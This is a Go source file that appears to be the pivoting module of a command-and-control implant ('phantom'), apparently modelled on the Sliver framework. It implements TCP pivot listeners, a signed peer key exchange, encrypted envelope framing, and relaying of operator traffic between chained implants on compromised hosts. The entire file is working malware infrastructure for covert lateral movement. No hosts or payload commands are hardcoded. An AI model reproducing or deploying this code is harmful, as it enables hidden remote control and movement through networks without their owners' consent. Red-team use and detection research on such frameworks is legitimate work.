package pivots


import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"io"
	"net"
	"sync"
	"time"

	"log"

	consts "github.com/cryptdefender3232/phantom/implant/phantom/constants"
	"github.com/cryptdefender3232/phantom/implant/phantom/cryptography"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"
)

var (
	ErrFailedWrite = errors.New("failed to write")
	ErrFailedKeyExchange = errors.New("failed key exchange")

	pivotListeners        = &sync.Map{}
	stoppedPivotListeners = &sync.Map{}

	listenerID = uint32(0)

	MyPeerID = generatePeerID()

	pivotReadDeadline  = 10 * time.Second
	pivotWriteDeadline = 10 * time.Second
)

func generatePeerID() int64 {
	buf := make([]byte, 8)
	_, err := rand.Read(buf)
	if err != nil {
		return time.Now().UnixNano()
	}
	peerID := int64(binary.LittleEndian.Uint64(buf))
	if peerID == int64(0) {
		return time.Now().UnixNano()
	}
	return peerID
}

type CreateListener func(string, chan<- *pb.Envelope, ...bool) (*PivotListener, error)

func GetListeners() []*pb.PivotListener {
	listeners := []*pb.PivotListener{}
	pivotListeners.Range(func(key interface{}, value interface{}) bool {
		listener := value.(*PivotListener)
		listeners = append(listeners, listener.ToProtobuf())
		return true
	})
	return listeners
}

func AddListener(listener *PivotListener) {
	log.Printf("[pivot] my peer id: %d", MyPeerID)
	log.Printf("[pivot] adding listener: %s", listener.BindAddress)
	pivotListeners.Store(listener.ID, listener)
}

func RemoveListener(id uint32) {
	if listener, ok := pivotListeners.LoadAndDelete(id); ok {
		listener.(*PivotListener).Stop()
	}
}

func RestartAllListeners(send chan<- *pb.Envelope) {
	stoppedPivotListeners.Range(func(key, value interface{}) bool {
		stoppedListener := value.(*PivotListener)
		if createListener, ok := SupportedPivotListeners[stoppedListener.Type]; ok {
			listener, err := createListener(stoppedListener.BindAddress, send, stoppedListener.Options...)
			if err != nil {
				log.Printf("[pivot] failed to restart listener: %s", err)
				return false
			}
			go listener.Start()
			AddListener(listener)
		}
		return true
	})
	stoppedPivotListeners = &sync.Map{}
}

func StopAllListeners() {
	pivotListeners.Range(func(key, value interface{}) bool {
		value.(*PivotListener).Stop()
		return true
	})
	stoppedPivotListeners = pivotListeners
	pivotListeners = &sync.Map{}
}

func StartListener(id uint32) {
	if listener, ok := pivotListeners.Load(id); ok {
		listener.(*PivotListener).Start()
	}
}

func StopListener(id uint32) {
	if listener, ok := pivotListeners.Load(id); ok {
		listener.(*PivotListener).Stop()
	}
}

func SendToPeer(envelope *pb.Envelope) (int64, bool, error) {
	pivotPeerEnvelope := &pb.PivotPeerEnvelope{}
	err := proto.Unmarshal(envelope.Data, pivotPeerEnvelope)
	if err != nil {
		log.Printf("Failed to unmarshal peer envelope: %s", err)
		return 0, false, err
	}

	log.Printf("my peer envelope: %+v", pivotPeerEnvelope)

	nextPeerID, err := findNextPeerID(pivotPeerEnvelope)
	if err != nil {
		log.Printf("Failed to find next peer id: %s", err)
		return 0, false, err
	}

	sent := false
	pivotListeners.Range(func(key interface{}, value interface{}) bool {
		listener := value.(*PivotListener)
		pivotConn, ok := listener.PivotConnections.Load(nextPeerID)
		if ok {
			pivot := pivotConn.(*NetConnPivot)
			pivot.Downstream <- envelope
			sent = true
			return false
		}
		return !sent
	})
	if !sent {
		log.Printf("Failed to find peer with id %d", nextPeerID)
		return nextPeerID, false, errors.New("peer not found")
	}
	return nextPeerID, sent, nil
}

func findNextPeerID(pivotPeerEnvelope *pb.PivotPeerEnvelope) (int64, error) {
	for index, peer := range pivotPeerEnvelope.Peers {
		if peer.PeerID == MyPeerID {
			if 0 <= index-1 {
				return pivotPeerEnvelope.Peers[index-1].PeerID, nil
			}
		}
	}
	return int64(0), errors.New("next peer not found")
}

type PivotListener struct {
	ID               uint32
	Type             pb.PivotType
	Listener         net.Listener
	PivotConnections *sync.Map
	BindAddress      string
	Upstream         chan<- *pb.Envelope
	Options          []bool
}

func (l *PivotListener) ToProtobuf() *pb.PivotListener {
	pivotPeers := []*pb.NetConnPivot{}
	l.PivotConnections.Range(func(key interface{}, value interface{}) bool {
		pivot := value.(*NetConnPivot)
		pivotPeers = append(pivotPeers, pivot.ToProtobuf())
		return true
	})
	return &pb.PivotListener{
		ID:          l.ID,
		Type:        l.Type,
		BindAddress: l.BindAddress,
		Pivots:      pivotPeers,
	}
}

func (p *PivotListener) Start() {
	for {
		conn, err := p.Listener.Accept()
		if err != nil {
			log.Printf("[tcp-pivot] accept error: %s", err)
			return
		}
		pivotConn := &NetConnPivot{
			conn:          conn,
			readMutex:     &sync.Mutex{},
			writeMutex:    &sync.Mutex{},
			readDeadline:  pivotReadDeadline,
			writeDeadline: pivotWriteDeadline,
			upstream:      p.Upstream,
			Downstream:    make(chan *pb.Envelope),
		}
		go pivotConn.Start(p.PivotConnections)
	}
}

func (l *PivotListener) Stop() {
	l.Listener.Close()

	connectionIDs := []int64{}
	l.PivotConnections.Range(func(key interface{}, value interface{}) bool {
		connectionIDs = append(connectionIDs, key.(int64))
		return true
	})
	for _, id := range connectionIDs {
		pivotConn, ok := l.PivotConnections.LoadAndDelete(id)
		if ok {
			pivotConn.(*NetConnPivot).Close()
		}
	}
	l.PivotConnections = &sync.Map{}
}

func ListenerID() uint32 {
	listenerID++
	return listenerID
}

type NetConnPivot struct {
	downstreamPeerID int64
	conn             net.Conn
	readMutex        *sync.Mutex
	writeMutex       *sync.Mutex
	cipherCtx        *cryptography.CipherContext
	readDeadline     time.Duration
	writeDeadline    time.Duration

	upstream   chan<- *pb.Envelope
	Downstream chan *pb.Envelope
}

func (p *NetConnPivot) DownstreamPeerID() int64 {
	return p.downstreamPeerID
}

func (p *NetConnPivot) ToProtobuf() *pb.NetConnPivot {
	return &pb.NetConnPivot{
		PeerID:        p.downstreamPeerID,
		RemoteAddress: p.RemoteAddress(),
	}
}

func (p *NetConnPivot) Start(pivots *sync.Map) {
	defer func() {
		p.conn.Close()
	}()
	err := p.peerKeyExchange()
	if err != nil {
		return
	}
	log.Printf("[pivot] peer key exchange completed successfully with peer %d", p.downstreamPeerID)

	pivots.Store(p.DownstreamPeerID(), p)
	defer pivots.Delete(p.DownstreamPeerID())

	go func() {
		defer close(p.Downstream)
		for {
			envelope, err := p.readEnvelope()
			if err != nil {
				return
			}
			if envelope.Type == pb.MsgPivotPeerPing {
				log.Printf("[pivot] received peer ping, sending peer pong ...")
				p.Downstream <- &pb.Envelope{
					Type: pb.MsgPivotPeerPing,
					Data: envelope.Data,
				}
			} else if envelope.Type == pb.MsgPivotPeerEnvelope {
				log.Printf("[pivot] received peer envelope, upstreaming (%d) ...", envelope.Type)
				peerEnvelope := &pb.PivotPeerEnvelope{}
				err := proto.Unmarshal(envelope.Data, peerEnvelope)
				if err != nil {
					log.Printf("[pivot] error un-marshalling peer envelope: %s", err)
					continue
				}
				peerEnvelope.Peers = append(peerEnvelope.Peers, &pb.PivotPeer{
					PeerID: MyPeerID,
					Name:   consts.PhantomName,
				})
				envelope.Data, _ = proto.Marshal(peerEnvelope)
				p.upstream <- envelope
			} else {
				log.Printf("[pivot] received unknown message type (%d), dropping ...", envelope.Type)
				continue
			}
		}
	}()

	for envelope := range p.Downstream {
		err := p.writeEnvelope(envelope)
		if err != nil {
			if p.downstreamPeerID != 0 {
				p.upstream <- &pb.Envelope{
					Type: pb.MsgPivotPeerFailure,
					Data: mustMarshal(&pb.PivotPeerFailure{
						Type:   pb.PeerFailureType_DISCONNECT,
						PeerID: p.downstreamPeerID,
					}),
				}
			}
			return
		}
	}
}

func (p *NetConnPivot) peerKeyExchange() error {
	p.conn.SetReadDeadline(time.Now().Add(tcpPivotReadDeadline))
	peerHelloRaw, err := p.read()
	p.conn.SetReadDeadline(time.Time{})
	if err != nil {
		log.Printf("[pivot] peer read failure: %s", err)
		return ErrFailedKeyExchange
	}
	peerHello := &pb.PivotHello{}
	err = proto.Unmarshal(peerHelloRaw, peerHello)
	if err != nil {
		log.Printf("[pivot] unmarshal failure: %s", err)
		return ErrFailedKeyExchange
	}
	validPeer := cryptography.MinisignVerify(peerHello.PublicKey, peerHello.PublicKeySignature)
	if !validPeer {
		log.Printf("[pivot] invalid peer key")
		return ErrFailedKeyExchange
	}
	p.downstreamPeerID = peerHello.PeerID
	sessionKey := cryptography.RandomSymmetricKey()
	p.cipherCtx = cryptography.NewCipherContext(sessionKey)
	ciphertext, err := cryptography.AgeEncryptToPeer(peerHello.PublicKey, peerHello.PublicKeySignature, sessionKey[:])
	if err != nil {
		log.Printf("[pivot] peer encryption failure: %s", err)
		return ErrFailedKeyExchange
	}
	peerResponse, _ := proto.Marshal(&pb.PivotHello{
		PublicKey:          []byte(cryptography.PeerAgePublicKey),
		PublicKeySignature: cryptography.PeerAgePublicKeySignature,
		SessionKey:         ciphertext,
	})
	p.conn.SetWriteDeadline(time.Now().Add(tcpPivotWriteDeadline))
	err = p.write(peerResponse)
	p.conn.SetWriteDeadline(time.Time{})
	if err != nil {
		log.Printf("[pivot] peer write failure: %s", err)
		return ErrFailedKeyExchange
	}
	return nil
}

func (p *NetConnPivot) write(message []byte) error {
	p.writeMutex.Lock()
	defer p.writeMutex.Unlock()
	n, err := p.conn.Write(p.lengthOf(message))
	if err != nil {
		log.Printf("[pivot] Error writing message length: %v", err)
		return err
	}
	if n != 4 {
		log.Printf("[pivot] Error writing message length: %v", err)
		return ErrFailedWrite
	}

	total := 0
	chunk := 1024
	for total < len(message) {
		if total+chunk <= len(message) {
			n, err = p.conn.Write(message[total : total+chunk])
		} else {
			n, err = p.conn.Write(message[total:])
		}
		total += n
		if err != nil {
			log.Printf("[pivot] Error writing message: %v", err)
			return err
		}
	}

	return nil
}

func (p *NetConnPivot) read() ([]byte, error) {
	p.readMutex.Lock()
	defer p.readMutex.Unlock()
	dataLengthBuf := make([]byte, 4)

	n, err := io.ReadFull(p.conn, dataLengthBuf)

	if err != nil || n != 4 {
		log.Printf("[pivot] Error (read msg-length): %v\n", err)
		return nil, err
	}

	dataLength := int(binary.LittleEndian.Uint32(dataLengthBuf))
	if dataLength <= 0 {
		log.Printf("[pivot] read error: %s\n", err)
		return nil, errors.New("[pivot] zero data length")
	}
	dataBuf := make([]byte, dataLength)

	n, err = io.ReadFull(p.conn, dataBuf)

	if err != nil || n != dataLength {
		log.Printf("[pivot] read error: %s\n", err)
		return nil, err
	}

	return dataBuf, err
}

func (p *NetConnPivot) lengthOf(message []byte) []byte {
	dataLengthBuf := new(bytes.Buffer)
	binary.Write(dataLengthBuf, binary.LittleEndian, uint32(len(message)))
	return dataLengthBuf.Bytes()
}

func (p *NetConnPivot) writeEnvelope(envelope *pb.Envelope) error {
	data, err := proto.Marshal(envelope)
	if err != nil {
		log.Printf("[pivot] Marshaling error: %s", err)
		return err
	}
	data, err = p.cipherCtx.Encrypt(data)
	if err != nil {
		log.Printf("[pivot] Encryption error: %s", err)
		return err
	}
	return p.write(data)
}

func (p *NetConnPivot) readEnvelope() (*pb.Envelope, error) {
	data, err := p.read()
	if err != nil {
		log.Printf("[pivot] Error reading message: %v", err)
		return nil, err
	}
	data, err = p.cipherCtx.DecryptWithoutSignatureCheck(data)
	if err != nil {
		log.Printf("[pivot] Decryption error: %s", err)
		return nil, err
	}
	envelope := &pb.Envelope{}
	err = proto.Unmarshal(data, envelope)
	if err != nil {
		log.Printf("[pivot] Unmarshal envelope error: %v", err)
		return nil, err
	}
	return envelope, nil
}

func (p *NetConnPivot) RemoteAddress() string {
	remoteAddr := p.conn.RemoteAddr()
	if remoteAddr != nil {
		return remoteAddr.String()
	}
	return ""
}

func (p *NetConnPivot) Close() error {
	return p.conn.Close()
}

func mustMarshal(msg proto.Message) []byte {
	data, _ := proto.Marshal(msg)
	return data
}
